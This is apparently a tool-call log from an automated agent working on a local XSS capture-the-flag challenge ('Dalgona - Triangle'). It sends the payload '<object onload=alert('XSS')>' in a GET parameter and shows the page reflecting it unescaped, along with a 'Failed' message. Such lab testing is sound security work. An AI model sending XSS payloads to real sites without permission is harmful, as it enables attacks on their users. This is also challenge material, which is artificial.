# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7
- **Identifier**: try_object_onload_alert
- **Call ID**: 3Kl9MvCpJwBfQFaZHRbmZvUqiUy

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<object onload=alert('XSS')>
redirect-times: 3
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32831/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32831/page)
[info] request packet (222 bytes):
GET /page?name=%3Cobject+onload%3Dalert%28%27XSS%27%29%3E HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32831 is open
[info] dns: 103ns, connect: 435.733µs, server: 189.669219ms, total: 191.388397ms
[info] response: HTTP/1.0 200 OK (body size: 944)
[info] request packet [size:222] saved to /home/djx/yakit-projects/temp/http-request-739389413.txt
[info] response packet [size:1099] saved to /home/djx/yakit-projects/temp/http-response-3763335111.txt
[info] response packet (1099 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 10 Dec 2026 03:27:22 GMT
Content-Length: 944


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss14.css">
            <title>Dalgona - Triangle</title>
        </head>
    
        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Failed! Try again!</div>
                    <input type=text name=name placeholder="Enter your name...">
                    <object onload=alert('XSS')>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
